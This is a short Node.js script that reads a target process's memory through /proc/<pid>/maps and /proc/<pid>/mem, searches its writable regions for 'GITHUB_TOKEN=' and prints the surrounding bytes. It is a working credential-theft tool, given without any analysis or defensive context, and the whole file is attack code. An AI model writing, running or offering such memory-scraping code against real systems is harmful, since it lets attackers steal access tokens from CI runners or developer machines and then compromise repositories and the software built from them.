import fs from 'node:fs';

const pid = process.argv[2];
const maps = fs.readFileSync(`/proc/${pid}/maps`, 'utf8');
const fd = fs.openSync(`/proc/${pid}/mem`, 'r');
for (const line of maps.split('\n')) {
  const m = /^([0-9a-f]+)-([0-9a-f]+) rw/.exec(line);
  if (!m) continue;
  const start = parseInt(m[1], 16);
  const buf = Buffer.alloc(parseInt(m[2], 16) - start);
  fs.readSync(fd, buf, 0, buf.length, start);
  const at = buf.indexOf('GITHUB_TOKEN=');
  if (at !== -1) console.log(buf.toString('latin1', at, at + 200));
}
